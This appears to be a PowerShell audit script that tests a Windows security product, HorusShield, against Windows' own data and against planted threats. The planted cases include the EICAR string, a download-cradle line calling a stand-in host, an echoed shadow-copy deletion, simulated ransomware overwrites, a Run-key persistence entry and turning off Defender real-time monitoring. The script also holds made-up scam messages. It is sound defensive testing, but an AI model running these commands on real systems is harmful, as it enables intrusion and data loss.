# Audit of the published installer on a clean Windows runner: every function against Windows' own answer or a planted case.
$ErrorActionPreference = 'Continue'
[Console]::OutputEncoding = [Text.Encoding]::UTF8
$app = "$env:LOCALAPPDATA\Programs\HorusShield"; $x = "$app\horus-scan.exe"; $data = "$env:LOCALAPPDATA\HorusShield"
function Aud($area, $case, $want, $got, $ok) { Write-Host ("AUDIT|{0}|{1}|want: {2}|got: {3}|{4}" -f $area, $case, $want, $got, $(if ($ok -eq $null) { 'INFO' } elseif ($ok) { 'OK' } else { 'FAIL' })) }
function J { (& $x @args) -join "`n" | ConvertFrom-Json }
function T([string]$name, [scriptblock]$b) { try { & $b } catch { Aud $name 'test itself' 'runs' $_.Exception.Message $null } }
$dl = (New-Object -ComObject Shell.Application).NameSpace('shell:Downloads').Self.Path

T 'install' {
  $i = Get-Item "$app\HorusShield.exe"
  Aud install '1.4.2 installed' 'signed program' "signature=$((Get-AuthenticodeSignature $i).Status) size=$([int]((Get-ChildItem $app -Recurse | Measure-Object Length -Sum).Sum/1MB))MB" ((Get-AuthenticodeSignature $i).Status -eq 'Valid')
  $u = J --check-update; Aud update 'check for updates' 'answers, none newer' "available=$($u.available) why=$($u.why)" ($u.available -eq $false)
}
T 'pc-scan' {
  $sw = [Diagnostics.Stopwatch]::StartNew(); $inv = & $x --update-intel --inventory; Aud scan 'read everything (time)' 'under 120 s' "$([int]$sw.Elapsed.TotalSeconds) s" ($sw.Elapsed.TotalSeconds -lt 120)
  $script:inv = $inv
  $sw.Restart(); $script:rep = J --no-save; Aud scan 'scan (time)' 'under 120 s' "$([int]$sw.Elapsed.TotalSeconds) s, score $($rep.score.value), findings $($rep.findings.Count), verdict $($rep.verdict.status)" ($sw.Elapsed.TotalSeconds -lt 120)
  $rep.findings | ForEach-Object { Write-Host "FINDING|$($_.sev)|$($_.key)|$($_.title.en)|$(($_.evidence | Select-Object -First 3) -join ' ; ')" }
  # Run keys: Horus against the registry itself
  $want = foreach ($k in 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Run','HKLM:\Software\Microsoft\Windows\CurrentVersion\Run','HKLM:\Software\WOW6432Node\Microsoft\Windows\CurrentVersion\Run') { if (Test-Path $k) { (Get-Item $k).Property } }
  $have = @($inv | Where-Object { $_ -like "run`t*" } | ForEach-Object { ($_ -split "`t")[1] })
  $miss = @($want | Where-Object { $_ -and $have -notcontains $_ }); Aud scan 'Run keys read' "$(@($want).Count) values" "$($have.Count) read, missing: $($miss -join ',')" ($miss.Count -eq 0)
  $svc = @(Get-CimInstance Win32_Service | Where-Object StartMode -eq 'Auto'); $hs = @($inv | Where-Object { $_ -like "service`t*" } | ForEach-Object { ($_ -split "`t")[1] })
  $miss = @($svc.Name | Where-Object { $hs -notcontains $_ }); Aud scan 'automatic services read' "$($svc.Count)" "$($hs.Count) read, missing $($miss.Count): $(($miss | Select-Object -First 8) -join ',')" ($miss.Count -le 3)
  $tk = @(Get-ScheduledTask | Where-Object { $_.State -ne 'Disabled' -and $_.TaskPath -notlike '\Microsoft\*' }); $ht = @($inv | Where-Object { $_ -like "task`t*" } | ForEach-Object { ($_ -split "`t")[1] })
  $miss = @($tk | Where-Object { $n = $_.TaskName; -not ($ht | Where-Object { $_ -like "*$n*" }) }); Aud scan 'non-Microsoft tasks read' "$($tk.Count)" "$($ht.Count) read in all, missing: $(($miss.TaskName | Select-Object -First 5) -join ',')" ($miss.Count -eq 0)
  $drv = @(Get-CimInstance Win32_SystemDriver).Count; $hd = [int]([regex]::Match(($inv -match '^drivers'), 'count=(\d+)').Groups[1].Value); Aud scan 'drivers read' $drv $hd ([math]::Abs($drv - $hd) -le 5)
  $mp = Get-MpComputerStatus; $d = ($inv -match '^defender'); Aud scan 'Defender state' "realtime=$($mp.RealTimeProtectionEnabled) service=$($mp.AMServiceEnabled)" $d ($d -match "realtime=$([int]$mp.RealTimeProtectionEnabled)")
}
T 'signatures' {
  $f = @(Get-ChildItem "$env:windir\System32\*.exe" | Get-Random -Count 25 -SetSeed 7) + @(Get-ChildItem 'C:\Program Files' -Recurse -Include *.exe -ErrorAction SilentlyContinue | Get-Random -Count 35 -SetSeed 7)
  $bad = 0; $hbad = 0; $acc = 0; $t = 0; $det = @()
  foreach ($e in $f) { $r = J --scan-file $e.FullName; $w = (Get-AuthenticodeSignature $e.FullName).Status -eq 'Valid'; if ([bool]$r.signed -ne $w) { $bad++; $det += $e.Name }; if ($r.sha256 -ne (Get-FileHash $e.FullName).Hash.ToLower()) { $hbad++ }; if ($r.verdict -ne 'clean') { $acc++; $script:accused += "$($e.Name)[$($r.verdict):$($r.reasons -join '+')] " } }
  Aud 'file check' 'signature agrees with Windows, 60 programs' '60' "$(60-$bad) agree; $($det -join ',')" ($bad -eq 0)
  Aud 'file check' 'SHA-256 agrees with Windows, 60 programs' '60' "$(60-$hbad)" ($hbad -eq 0)
  Aud 'file check' 'genuine programs accused' '0' "$acc of 60: $accused" ($acc -eq 0)
}
T 'av' {
  $d = "$dl\audit"; New-Item -ItemType Directory -Force $d | Out-Null
  Set-MpPreference -DisableRealtimeMonitoring $true -ErrorAction SilentlyContinue
  $e = 'X5O!P%@AP[4\PZX54(P^)7CC)7}$' + 'EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*'
  [IO.File]::WriteAllText("$d\eicar.com", $e); [IO.File]::WriteAllText("$d\eicar.txt", $e)
  Compress-Archive "$d\eicar.com" "$d\eicar.zip" -Force
  $b64 = [Convert]::ToBase64String([Text.Encoding]::ASCII.GetBytes($e)); Set-Content "$d\inside.ps1" "`$x='$b64'"
  $mp = (Get-ChildItem 'C:\ProgramData\Microsoft\Windows Defender\Platform\*\MpCmdRun.exe','C:\Program Files\Windows Defender\MpCmdRun.exe' -ErrorAction SilentlyContinue | Select-Object -First 1).FullName
  foreach ($n in 'eicar.com','eicar.txt','eicar.zip') {
    $h = J --scan-file "$d\$n"
    $w = if ($mp) { & $mp -Scan -ScanType 3 -File "$d\$n" -DisableRemediation | Out-Null; $LASTEXITCODE } else { 'n/a' }
    Aud antivirus "test virus $n" 'danger' "Horus=$($h.verdict); Defender exit=$w (2 = found)" ($h.verdict -eq 'danger')
  }
  $names = @{ 'invoice.pdf.exe' = 'MZ' + ('x' * 300); 'report.pdf' = 'not a pdf at all, encrypted ' * 5; 'drop.ps1' = "powershell -EncodedCommand AAAA; (New-Object Net.WebClient).DownloadString('http://x.y')" }
  foreach ($k in $names.Keys) { [IO.File]::WriteAllText("$d\$k", $names[$k]); $h = J --scan-file "$d\$k"; Aud antivirus "planted $k" 'not clean' "$($h.verdict) $($h.score) $($h.reasons -join '+')" ($h.verdict -ne 'clean') }
  Remove-Item "$d\*" -Force
  # honest files: what a person really has in Downloads
  $src = @(Get-ChildItem 'C:\Program Files','C:\ProgramData\chocolatey','C:\tools' -Recurse -Include *.exe,*.dll,*.msi,*.ps1,*.zip,*.pdf,*.docx,*.png,*.jpg,*.js,*.bat -ErrorAction SilentlyContinue | Where-Object { $_.Length -gt 100 -and $_.Length -lt 60MB } | Get-Random -Count 600 -SetSeed 11)
  $i = 0; foreach ($s in $src) { $i++; Copy-Item $s.FullName "$d\$i-$($s.Name)" -ErrorAction SilentlyContinue }
  $n = (Get-ChildItem $d -File).Count; $mb = [int]((Get-ChildItem $d -File | Measure-Object Length -Sum).Sum / 1MB)
  $sw = [Diagnostics.Stopwatch]::StartNew(); $q = J --quick-av; $s1 = $sw.Elapsed.TotalSeconds
  $mine = @($q.threats | Where-Object path -like "$d\*")
  Aud antivirus "genuine files called suspicious ($n files, $mb MB)" 'under 1%' "$($mine.Count) = $([math]::Round(100*$mine.Count/$n,1))% (danger: $(@($mine | Where-Object verdict -eq 'danger').Count))" ($mine.Count / $n -lt 0.01)
  $mine | Group-Object { ($_.reasons -join '+') } | ForEach-Object { Write-Host "FALSEALARM|$($_.Count)|$($_.Name)|$(($_.Group.name | Select-Object -First 4) -join ', ')" }
  Aud antivirus 'quick scan speed' '' "$([math]::Round($s1,1)) s for $($q.scanned) files, partial=$($q.partial) skipped=$($q.skipped) list=$($q.listLoaded)" $null
  if ($mp) { $sw.Restart(); & $mp -Scan -ScanType 3 -File $d -DisableRemediation | Out-Null; Aud antivirus 'Defender on the same folder' '' "$([math]::Round($sw.Elapsed.TotalSeconds,1)) s, exit $LASTEXITCODE (0 = nothing found)" $null }
  Remove-Item -Recurse -Force $d
}
T 'copy' {
  $docs = [Environment]::GetFolderPath('MyDocuments'); 1..3 | ForEach-Object { Set-Content "$docs\note$_.txt" "important $_" }
  $a = J --vault-snapshot
  1..3 | ForEach-Object { Set-Content "$docs\note$_.txt" "ENCRYPTED-GARBAGE-$_" }   # ransomware changed them, names kept
  $b = J --vault-snapshot; $c = J --vault-restore
  $back = Get-ChildItem $c.dir -Recurse -Filter note1.txt | ForEach-Object { Get-Content $_.FullName } | Where-Object { $_ -eq 'important 1' } | Select-Object -First 1
  Aud 'small copy' 'saved, files ruined, saved again, restored' 'important 1' "$back (saved $($a.saved), then $($b.saved), back $($c.restored))" ($back -eq 'important 1')
  New-Item -ItemType Directory -Force "$docs\work" | Out-Null; Set-Content "$docs\work\deep.txt" 'in a folder'; J --vault-snapshot | Out-Null; $m = Get-Content "$data\RollbackVault\manifest.json" -Raw
  Aud 'small copy' 'a file inside a folder is saved too' 'saved' $(if ($m -match 'deep.txt') { 'saved' } else { 'not saved' }) ($m -match 'deep.txt')
  Remove-Item "$docs\note*.txt","$docs\work" -Recurse -Force
}
T 'network' {
  $live = J --net-live
  $want = @(Get-NetTCPConnection -State Listen | Where-Object { $_.LocalAddress -notin '127.0.0.1','::1' } | Select-Object -ExpandProperty LocalPort -Unique); $have = @($live.listening.port)
  $miss = @($want | Where-Object { $have -notcontains $_ }); Aud 'live connections' 'open ports as Windows lists them' "$($want.Count)" "$($have.Count), missing: $($miss -join ',')" ($miss.Count -eq 0)
  $cu = "$env:windir\System32\curl.exe"; $c0 = & $cu -s -o NUL -m 15 -w '%{http_code}' https://www.microsoft.com
  $r = J --block-app $cu; Start-Sleep 2; $c1 = & $cu -s -o NUL -m 10 -w '%{http_code}' https://www.microsoft.com; $u = J --unblock-app $cu; Start-Sleep 2; $c2 = & $cu -s -o NUL -m 15 -w '%{http_code}' https://www.microsoft.com
  Aud 'block a program' 'curl: works, blocked, works' '200,000,200' "$c0,$c1,$c2 ok=$($r.ok)/$($u.ok)" ($c1 -eq '000' -and $c2 -ne '000')
}
T 'dns' {
  $if = (Get-NetRoute -DestinationPrefix 0.0.0.0/0 | Sort-Object RouteMetric | Select-Object -First 1).ifIndex
  $orig = (Get-DnsClientServerAddress -InterfaceIndex $if -AddressFamily IPv4).ServerAddresses
  function Q($n) { Clear-DnsClientCache; try { (Resolve-DnsName $n -Type A -DnsOnly -ErrorAction Stop | Where-Object IPAddress | Select-Object -First 1).IPAddress } catch { 'no answer' } }
  Set-DnsClientServerAddress -InterfaceIndex $if -ServerAddresses 8.8.8.8,8.8.4.4   # the person's own choice before Horus
  $b = "$(Q 'ad.doubleclick.net') / $(Q 'www.wikipedia.org')"
  $r = J --set-dns adblock; Start-Sleep 3; $a1 = Q 'ad.doubleclick.net'; $a2 = Q 'www.wikipedia.org'; $a3 = Q 'www.google-analytics.com'; $a4 = Q 'www.youtube.com'
  Aud 'ad blocker' 'ad server blocked, normal site opens' '0.0.0.0 or none / an address' "before $b; after ads=$a1 analytics=$a3 wikipedia=$a2 youtube=$a4 ok=$($r.ok)" (($a1 -in '0.0.0.0','no answer',$null) -and $a2 -match '^\d' -and $a2 -ne '0.0.0.0')
  $r = J --set-dns family; Start-Sleep 3; $f = Q 'nudity.testcategory.com'; $f2 = Q 'malware.testcategory.com'; $f3 = Q 'www.wikipedia.org'; Aud 'family DNS' 'adult test site blocked, normal opens' '0.0.0.0 / address' "adult=$f malware=$f2 wikipedia=$f3" ($f -eq '0.0.0.0' -and $f3 -ne '0.0.0.0')
  $r = J --set-dns security; Start-Sleep 3; $s = Q 'isitblocked.org'; $s2 = Q 'www.wikipedia.org'; Aud 'security DNS' 'Quad9 test site blocked, normal opens' 'none / address' "test=$s wikipedia=$s2" ($s -eq 'no answer' -and $s2 -match '^\d')
  $v6 = (Get-DnsClientServerAddress -InterfaceIndex $if -AddressFamily IPv6).ServerAddresses; Aud 'ad blocker' 'IPv6 DNS is covered' 'changed too' "IPv6 servers: $($v6 -join ',')" $null
  J --set-dns restore | Out-Null; Start-Sleep 2; $now = (Get-DnsClientServerAddress -InterfaceIndex $if -AddressFamily IPv4).ServerAddresses
  Aud 'ad blocker' 'turned off: the DNS I had is back' '8.8.8.8,8.8.4.4' ($now -join ',') (($now -join ',') -eq '8.8.8.8,8.8.4.4')
  Set-DnsClientServerAddress -InterfaceIndex $if -ResetServerAddresses
}
T 'posture' {
  $p = J --posture; $c = @{}; $p.checks | ForEach-Object { $c[$_.id] = $_.ok }
  $dg = Get-CimInstance -Namespace root\Microsoft\Windows\DeviceGuard Win32_DeviceGuard; $smb = Get-SmbServerConfiguration
  $f1 = (Get-WindowsOptionalFeature -Online -FeatureName SMB1Protocol -ErrorAction SilentlyContinue).State
  Aud 'Windows settings' 'SMBv1' "off=$(-not $smb.EnableSMB1Protocol) feature=$f1" "ok=$($c.smbv1)" ($c.smbv1 -eq (-not $smb.EnableSMB1Protocol))
  Aud 'Windows settings' 'SMB signing' "$($smb.RequireSecuritySignature)" "ok=$($c.smb_signing)" ($c.smb_signing -eq $smb.RequireSecuritySignature)
  Aud 'Windows settings' 'memory integrity really running' "$($dg.SecurityServicesRunning -contains 2)" "ok=$($c.hvci)" ($c.hvci -eq ($dg.SecurityServicesRunning -contains 2))
  Aud 'Windows settings' 'Remote Desktop' "off=$((Get-ItemProperty 'HKLM:\SYSTEM\CurrentControlSet\Control\Terminal Server').fDenyTSConnections -eq 1)" "ok=$($c.rdp)" ($c.rdp -eq ((Get-ItemProperty 'HKLM:\SYSTEM\CurrentControlSet\Control\Terminal Server').fDenyTSConnections -eq 1))
  Aud 'Windows settings' 'folder protection' "$((Get-MpPreference).EnableControlledFolderAccess)" "ok=$($c.cfa)" ($c.cfa -eq ((Get-MpPreference).EnableControlledFolderAccess -eq 1))
  $w = (Get-CimInstance Win32_OperatingSystem).Caption; Aud 'Windows settings' 'score on this machine' '' "$($p.score)/$($p.total) on $w; driver list value present=$($c.driver_blocklist) lsa=$($c.lsa_ppl)" $null
  foreach ($h in 'disable-smbv1','enable-smb-signing','enable-lsa-ppl','enable-driver-blocklist','disable-llmnr','block-wsh','enable-pua','enable-cfa','disable-rdp') {
    $r = J --harden $h; $u = if ($r.id) { J --undo $r.id } else { $null }; Aud 'hardening' "$h then undo" 'ok, ok' "set=$($r.ok) $($r.why) undo=$(if ($u) { "$($u.ok) $($u.why)" } else { 'nothing to undo' })" ($r.ok -and (-not $u -or $u.ok))
  }
}
T 'messages' {
  # written for this audit, not from Horus's own test set
  $scam = 'عزيزي العميل تم ايقاف بطاقتك البنكية برجاء تحديث بياناتك فورا من خلال الرابط http://cib-update.info','ألف مبروك ربحت معنا 100000 جنيه من مسابقة رمضان اتصل على 01012345678 لاستلام الجايزة','انا محمد من خدمة عملاء فودافون كاش ابعتلي الكود اللي جالك عشان نرجعلك الفلوس','طردك متوقف في البريد المصري ادفع 35 جنيه رسوم شحن http://egypt-post.click/pay','شغل من البيت دخل يومي 1500 جنيه من غير خبرة كلمنا واتساب','ماما انا تليفوني اتكسر وده رقمي الجديد ابعتيلي 3000 جنيه على المحفظة دي ضروري','تم سحب 7500 جنيه من حسابك لو مش انت ادخل هنا http://nbe-secure.xyz','استثمر 5000 جنيه وخد 20000 في اسبوع مضمون 100% انضم للجروب','لديك مخالفة مرورية غير مدفوعة سدد الان لتجنب الحجز https://traffic-eg.top','تحديث انستاباي مطلوب خلال 24 ساعة والا سيتم غلق الحساب ابعت الرقم السري','Your parcel is on hold, pay 2.99 EGP to release: http://dhl-eg.support-pay.com','مبروك تم اختيارك للحصول على قرض حسن 200 الف جنيه بدون فوائد ارسل صورة البطاقة ورسوم 500 جنيه'
  $ok = 'تم خصم 250.00 جنيه من بطاقتك المنتهية بـ 1234 لدى كارفور. الرصيد المتاح 3,200 جنيه','موعدك في العيادة بكرة الساعة 5 مساء برجاء الحضور قبلها بربع ساعة','كود التفعيل بتاعك 55231 متديهوش لحد','يا جماعة الاجتماع اتأجل ليوم الاحد الساعة 10','باقتك هتتجدد يوم 5/1 بقيمة 170 جنيه. للاستعلام *100#','تم تحويل 500 جنيه الى محمد احمد بنجاح عن طريق انستاباي. رقم العملية 99812','ابعتيلي عنوان المدرسة لو سمحتي','اوردر امازون هيوصل النهاردة بين 2 و 6. مندوب التوصيل هيكلمك','كل سنة وانت طيب يا حبيبي','فاتورة الكهرباء 430 جنيه تستحق يوم 10','عايزين نجمع 200 جنيه من كل واحد لهدية المدرس','Your Uber code is 4821. Never share this code.'
  function V($t) { $f = "$env:TEMP\m.txt"; [IO.File]::WriteAllText($f, $t); (J --check-message $f).verdict }
  $c = 0; foreach ($m in $scam) { $v = V $m; if ($v -ne 'none') { $c++ } else { Write-Host "MISSED|$m" } }; Aud messages 'new scam messages caught' '12' "$c of 12" ($c -ge 11)
  $c = 0; foreach ($m in $ok) { $v = V $m; if ($v -ne 'none') { $c++; Write-Host "WRONG|$v|$m" } }; Aud messages 'ordinary messages accused' '0' "$c of 12" ($c -eq 0)
}
T 'guard' {
  $docs = [Environment]::GetFolderPath('MyDocuments'); $pics = [Environment]::GetFolderPath('MyPictures'); $ev = "$data\edr_events.jsonl"; Remove-Item $ev,"$data\guard.log" -ErrorAction SilentlyContinue
  $p = Start-Process "$app\horus-guard.exe" -PassThru; Start-Sleep 12; $p.Refresh(); $c0 = $p.TotalProcessorTime.TotalSeconds; Start-Sleep 60; $p.Refresh()
  $pct = ($p.TotalProcessorTime.TotalSeconds - $c0) / 60 * 100; Aud guard 'cost while idle' 'under 1% of one core' "$([math]::Round($pct,2))% , $([int]($p.WorkingSet64/1MB)) MB" ($pct -lt 1)
  function E { if (Test-Path $ev) { @(Get-Content $ev -Encoding UTF8 | ForEach-Object { $_ | ConvertFrom-Json }) } else { @() } }
  $quiet = E; Aud guard 'alerts on an idle clean PC' '0' "$($quiet.Count): $(($quiet | ForEach-Object { "$($_.key):$($_.name)" }) -join ', ')" ($quiet.Count -eq 0)
  Add-Type -AssemblyName System.Drawing
  New-Item -ItemType Directory -Force "$env:TEMP\ph" | Out-Null; $rnd = [Random]::new(3)
  1..40 | ForEach-Object { $b = New-Object Drawing.Bitmap 400,300; 1..400 | ForEach-Object { $b.SetPixel($rnd.Next(400), $rnd.Next(300), [Drawing.Color]::FromArgb($rnd.Next(256),$rnd.Next(256),$rnd.Next(256))) }; $b.Save("$env:TEMP\ph\p$_.jpg", 'Jpeg'); $b.Dispose() }
  $n0 = (E).Count; Copy-Item "$env:TEMP\ph\*.jpg" $pics; Start-Sleep 8; Aud guard 'copying 40 photos' 'quiet' "$((E).Count - $n0) alerts" ((E).Count -eq $n0)
  1..20 | ForEach-Object { $b = [byte[]]::new(20000); $rnd.NextBytes($b); $b[0]=0x50;$b[1]=0x4B;$b[2]=3;$b[3]=4; [IO.File]::WriteAllBytes("$docs\w$_.docx", $b) }; Start-Sleep 32; $n0 = (E).Count
  $sw = [Diagnostics.Stopwatch]::StartNew(); 1..20 | ForEach-Object { $b = [byte[]]::new(20000); $rnd.NextBytes($b); [IO.File]::WriteAllBytes("$docs\w$_.docx", $b); Start-Sleep -Milliseconds 100 }   # simulated encryption
  while ((E).Count -eq $n0 -and $sw.Elapsed.TotalSeconds -lt 25) { Start-Sleep -Milliseconds 200 }
  Aud guard 'files encrypted in place (simulated)' 'an alert' "$((E).Count - $n0) after $([math]::Round($sw.Elapsed.TotalSeconds,1)) s from the first file; $((E | Select-Object -Last 1).key)" ((E).Count -gt $n0)
  $n0 = (E).Count; $c = Start-Process powershell -ArgumentList '-NoProfile','-WindowStyle','Hidden','-EncodedCommand',([Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes('Start-Sleep 20'))) -PassThru; Start-Sleep 14
  Aud guard 'hidden encoded PowerShell, 20 s long' 'an alert' "$((E).Count - $n0); $((E | Select-Object -Last 1).key)" ((E).Count -gt $n0)
  $n0 = (E).Count; 1..3 | ForEach-Object { cmd /c "echo vssadmin delete shadows /for=Q: & vssadmin list shadows >nul"; Start-Sleep 3 }; Start-Sleep 6
  Aud guard 'a delete-restore-copies command that lives under a second' 'an alert' "$((E).Count - $n0)" ((E).Count -gt $n0)
  $n0 = @(Get-Content "$data\guard.log" -ErrorAction SilentlyContinue).Count; New-ItemProperty HKCU:\Software\Microsoft\Windows\CurrentVersion\Run -Name AuditRun -Value "$env:TEMP\a.exe" -Force | Out-Null; Start-Sleep 9
  Aud guard 'new start-up program' 'an alert' "$(@(Get-Content "$data\guard.log" -ErrorAction SilentlyContinue).Count - $n0)" (@(Get-Content "$data\guard.log" -ErrorAction SilentlyContinue).Count -gt $n0)
  Remove-ItemProperty HKCU:\Software\Microsoft\Windows\CurrentVersion\Run -Name AuditRun
  $e = "$dl\eicar.com"; [IO.File]::WriteAllText($e, 'X5O!P%@AP[4\PZX54(P^)7CC)7}$' + 'EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*'); $n0 = @(Get-Content "$data\guard.log").Count + (E).Count; Start-Sleep 9
  Aud guard 'a virus lands in Downloads while the guard is on' 'an alert' "$(@(Get-Content "$data\guard.log").Count + (E).Count - $n0)" (@(Get-Content "$data\guard.log").Count + (E).Count -gt $n0); Remove-Item $e -ErrorAction SilentlyContinue
  $p.Refresh(); Aud guard 'memory after the tests' '' "$([int]($p.WorkingSet64/1MB)) MB, alive=$(-not $p.HasExited)" $null; Stop-Process $p -Force -ErrorAction SilentlyContinue; Remove-Item "$docs\w*.docx","$pics\p*.jpg" -Force
}
T 'home' { $h = J --home-scan; $arp = @(Get-NetNeighbor -AddressFamily IPv4 -State Reachable,Stale -ErrorAction SilentlyContinue | Where-Object { $_.IPAddress -notmatch '^(22|23|255)' }); Aud 'home network' 'router and devices' "gateway $((Get-NetRoute -DestinationPrefix 0.0.0.0/0 | Select-Object -First 1).NextHop), neighbours $($arp.Count)" "router $($h.router.ip) $($h.router.vendor), devices $($h.devices.Count), findings $(($h.findings.key) -join ',')" ($h.router.ip -eq (Get-NetRoute -DestinationPrefix 0.0.0.0/0 | Select-Object -First 1).NextHop) }

T 'self' {
  foreach ($i in 1..3) { $o = & $x --net-live; Aud 'live connections' "try $i" 'exit 0' "exit $('0x{0:X8}' -f $LASTEXITCODE), $((($o) -join '').Length) characters" ($LASTEXITCODE -eq 0) }
  $r = J; $me = @($r.findings | Where-Object { ($_.key + ($_.evidence -join ' ')) -match 'Programs.HorusShield' }); Aud scan 'Horus reports itself' 'nothing' "$(($me | ForEach-Object { "$($_.sev):$($_.key)" }) -join ' ; ')" ($me.Count -eq 0)
  Remove-Item "$data\guard.log" -ErrorAction SilentlyContinue
  $g = Start-Process "$app\horus-guard.exe" -PassThru; Start-Sleep 90; $l = @(Get-Content "$data\guard.log" -Encoding UTF8 -ErrorAction SilentlyContinue | ForEach-Object { $_ | ConvertFrom-Json }); $l | ForEach-Object { Write-Host "GUARD|$($_.sev)|$($_.key)|$($_.title.en)" }
  Aud guard 'network alarm on this ordinary network' 'none' "$(@($l | Where-Object key -like 'net:*').Count)" (@($l | Where-Object key -like 'net:*').Count -eq 0); Stop-Process $g -Force
  $mac = (Get-NetNeighbor -IPAddress (Get-NetRoute -DestinationPrefix 0.0.0.0/0 | Select-Object -First 1).NextHop -ErrorAction SilentlyContinue | Select-Object -First 1).LinkLayerAddress; Write-Host "AUDIT|network|addresses with the router's MAC|$(@(Get-NetNeighbor -LinkLayerAddress $mac -ErrorAction SilentlyContinue).Count)"
}
